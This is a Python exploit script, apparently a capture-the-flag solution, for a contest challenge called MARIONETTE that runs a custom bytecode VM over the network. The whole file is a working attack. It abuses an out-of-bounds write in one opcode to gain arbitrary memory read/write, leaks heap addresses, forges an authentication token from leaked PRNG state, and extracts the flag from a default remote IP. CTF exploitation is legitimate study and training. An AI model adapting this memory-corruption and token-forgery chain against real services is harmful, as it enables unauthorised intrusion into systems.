#!/usr/bin/env python3
# CSCV 2026 - MARIONETTE (PuppetScript VM v1.3.0) exploit
#
# Vulnerability: SHUFFLE (opcode 0x60) normalizes negative indices only on the
# READ path; the WRITE path (mode != 0) uses the raw signed index
# (vm->puppets[index]) with no lower-bound check, giving an out-of-bounds write
# before the puppet array -> pool[1] (the puppet-array base) can be replaced by
# an arbitrary address.  That turns SHUFFLE into an arbitrary read/write.
#
# Chain:
#   1. Leak heap (GETSLOT) -> VM struct base (fixed heap layout).
#   2. Overwrite pool[1] with a controlled base, then overwrite vm+0x908 to
#      raise the puppet count (used as the SHUFFLE index modulus) -> full
#      arbitrary read/write.
#   3. Forge a valid "P" unlock frame (token derivable from the readable
#      PRNG state vm+0xab0 + static constant).  This sets vm->ready,
#      vm->bb0 (0x66 value check) and vm->bb8 (flag keystream seed).
#   4. Read vm+0xbb0, invert the check to derive the value opcode 0x66 wants,
#      enlarge a puppet's cap and run 0x66 to decrypt the flag in place,
#      then PRINTS it.
import struct, sys, time, re, os, subprocess, signal
from pwn import *

context.log_level = 'info'
M = 0xFFFFFFFFFFFFFFFF
FNV_OFF = 0xcbf29ce484223325
FNV_P = 0x100000001b3
C1 = (-0xae502812aa7333) & M
C2 = (-0x3b314601e57a13ad) & M
STATIC = 0x9fcefcacc5ea5bfb              # FUN_001033b0() = DAT_a048^a058^a068
VM_FROM_FIRST_PUPPET = 0xfa0             # calloc(0xbe8)+malloc(0x2c0)+malloc(0xd8)

# opcodes (recovered from the encrypted dispatch table)
PUSH=0x01; DUP=0x03; ADD=0x10; SUB=0x11; DIV=0x13
HALT=0x35; NEWSTR=0x40; GETSLOT=0x43; PRINTS=0x51; PRINTI=0x52; SHUFFLE=0x60
FLAGDEC=0x66
UNLOCK_TYPE = 0x50

def push(v): return bytes([PUSH]) + struct.pack('<Q', v & M)
def newstr(s): return bytes([NEWSTR]) + struct.pack('>H', len(s)) + s

def fnv(h, d):
    for b in d:
        h = ((h ^ b) * FNV_P) & M
    return h

def st(a): return ((a >> 33) ^ a) & M
def st_inv(y):
    a = y
    for _ in range(3): a = y ^ (a >> 33)
    return a & M
def inv(a): return pow(a, -1, 1 << 64)

def p_token(ab0):
    v = (st(ab0) * C1) & M
    w = (st(v) * C2) & M
    x = STATIC ^ w ^ (w >> 33)
    x = (st(x) * C1) & M
    x = (st(x) * C2) & M
    return st(x)

def value_for_bb0(bb0, ab0, ba0):
    a = (st_inv(bb0) * inv(C2)) & M
    a = (st_inv(a) * inv(C1)) & M
    x = st_inv(a)
    return (x ^ ba0 ^ ab0) & M

class Client:
    def __init__(self, host, port):
        self.io = remote(host, port)
        data = b''
        deadline = time.time() + 20
        while b'READY\n' not in data and time.time() < deadline:
            try:
                c = self.io.recv(timeout=1)
            except EOFError:
                break
            if c:
                data += c
        m = re.search(rb'SESSION NONCE ([0-9a-fA-F]{16})', data)
        if not m:
            raise RuntimeError("banner/nonce not received: %r" % data[-200:])
        self.nonce = int(m.group(1), 16)
        self.seq = 1; self.h18 = FNV_OFF; self.h20 = 0
        self.drain(1.5)
    def drain(self, t=1.0):
        try:
            while True:
                if not self.io.recv(timeout=t): break
        except Exception: pass
    def frame(self, typ, payload):
        self.drain()
        h = self.h18
        h = fnv(h, struct.pack('<I', self.seq))
        h = fnv(h, struct.pack('<Q', self.h20))
        h = fnv(h, payload)
        self.io.send(struct.pack('>B', typ) + struct.pack('>I', self.seq) +
                    struct.pack('>Q', h) + struct.pack('>H', len(payload)) + payload)
        self.seq += 1; self.h18 = h; self.h20 = h
        out = b''
        deadline = time.time() + 15
        idle = time.time() + 4
        while time.time() < deadline and time.time() < idle:
            try:
                d = self.io.recv(timeout=0.5)
            except EOFError:
                break
            if not d:
                continue
            out += d
            idle = time.time() + 4
            if b'#OK\n' in out:
                break
        return out
    def run(self, bc):
        return self.frame(1, struct.pack('>H', len(bc)) + bc)

def swrite(idx, val): return push(idx) + push(val) + push(1) + bytes([SHUFFLE])
def sread(idx): return push(idx) + push(0) + push(0) + bytes([SHUFFLE]) + bytes([PRINTI])

def exploit(c):
    # 1) heap leak
    bc = newstr(b'AAAA') + newstr(b'BBBB') + newstr(b'CCCC')
    bc += push(0) + bytes([GETSLOT]) + bytes([PRINTI]) + bytes([HALT])
    out = c.run(bc)
    m = re.search(rb'0x([0-9a-f]{16})', out)
    if not m:
        log.failure("leak failed: %r", out); return None
    first_puppet = int(m.group(1), 16)
    vm = first_puppet - VM_FROM_FIRST_PUPPET
    X = vm + 0x920
    log.info("first puppet=%#x vm=%#x", first_puppet, vm)

    # 2) bootstrap arbitrary read/write
    bc  = swrite(-2, X)                      # pool[1] = X (write base)
    bc += swrite(-3, 0x0000100000001000)     # vm+0x908/0x90c: max=count=0x1000
    bc += swrite(-1, vm)                     # vm+0x918 read base = vm
    bc += sread(0xab0 // 8)                  # PRNG state ab0
    bc += sread(0xba0 // 8)                  # ba0
    bc += sread(0xaa0 // 8)                  # owned[] count
    bc += bytes([HALT])
    out = c.run(bc)
    vals = re.findall(rb'0x([0-9a-f]{16})', out)
    if len(vals) < 3:
        log.failure("bootstrap failed: %r", out); return None
    ab0 = int(vals[0], 16); ba0 = int(vals[1], 16); owned = int(vals[2], 16) & 0xffffffff
    log.info("ab0=%#x ba0=%#x owned=%#x", ab0, ba0, owned)
    kcap = owned - 1
    if not (0 <= kcap <= 0x2f):
        log.failure("bad owned count %d", owned); return None

    # 3) unlock: P frame with valid token -> ready + bb0 + bb8
    c.frame(UNLOCK_TYPE, struct.pack('<Q', p_token(ab0)))

    # 4) read vm+0xbb0, derive value for opcode 0x66
    out = c.run(sread(0xbb0 // 8) + bytes([HALT]))
    vals = re.findall(rb'0x([0-9a-f]{16})', out)
    if not vals:
        log.failure("bb0 read failed: %r", out); return None
    bb0 = int(vals[0], 16)
    val = value_for_bb0(bb0, ab0, ba0)
    log.info("bb0=%#x value=%#x", bb0, val)

    # 5) raise cap of owned[kcap], run 0x66 to decrypt, print
    bc  = push(kcap) + bytes([GETSLOT])
    bc += bytes([DUP]) + push(X) + bytes([SUB]) + push(8) + bytes([DIV]) + push(1) + bytes([ADD])
    bc += push(0x0000020100000002) + push(1) + bytes([SHUFFLE])
    bc += bytes([DUP]) + push(val) + bytes([FLAGDEC])
    bc += bytes([PRINTS]) + bytes([HALT])
    return c.run(bc)

def run_local(binary, flagfile, port=9999):
    env = dict(os.environ)
    env['PUPPET_FLAG'] = flagfile
    env['PUPPET_PORT'] = str(port)
    srv = subprocess.Popen([binary], env=env, stdout=subprocess.DEVNULL,
                           stderr=subprocess.DEVNULL, stdin=subprocess.DEVNULL)
    time.sleep(1.2)
    try:
        c = Client('127.0.0.1', port)
        return exploit(c), c
    finally:
        srv.send_signal(signal.SIGTERM)
        try: srv.wait(timeout=2)
        except Exception: srv.kill()

def main():
    args = sys.argv[1:]
    here = os.path.dirname(os.path.abspath(__file__))
    binary = os.path.join(here, 'marionette')
    if '--local' in args:
        flagfile = '/tmp/marionette_flag.txt'
        with open(flagfile, 'w') as f:
            f.write('MPTC{local_verification_flag}\n')
        out, c = run_local(binary, flagfile)
        try: c.io.close()
        except Exception: pass
    else:
        host = args[0] if len(args) > 0 else '113.20.103.216'
        port = int(args[1]) if len(args) > 1 else 9999
        out = None
        for attempt in range(12):
            try:
                c = Client(host, port)
                log.info("nonce %#x (attempt %d)", c.nonce, attempt + 1)
                out = exploit(c)
                try: c.io.close()
                except Exception: pass
            except Exception as e:
                log.warning("attempt %d failed: %s", attempt + 1, e)
                out = None
            if out and any(l and not l.startswith(b'#') and not l.startswith(b'0x')
                           for l in out.split(b'\n')):
                break
            time.sleep(1)
    if not out:
        print("[-] exploit failed"); sys.exit(1)
    flag = None
    for line in out.split(b'\n'):
        if line and not line.startswith(b'#') and not line.startswith(b'0x'):
            flag = line.decode(errors='replace')
            print("[+] FLAG:", flag)
            break
    if not flag:
        print("[-] flag not found in output: %r" % out); sys.exit(1)

if __name__ == '__main__':
    main()
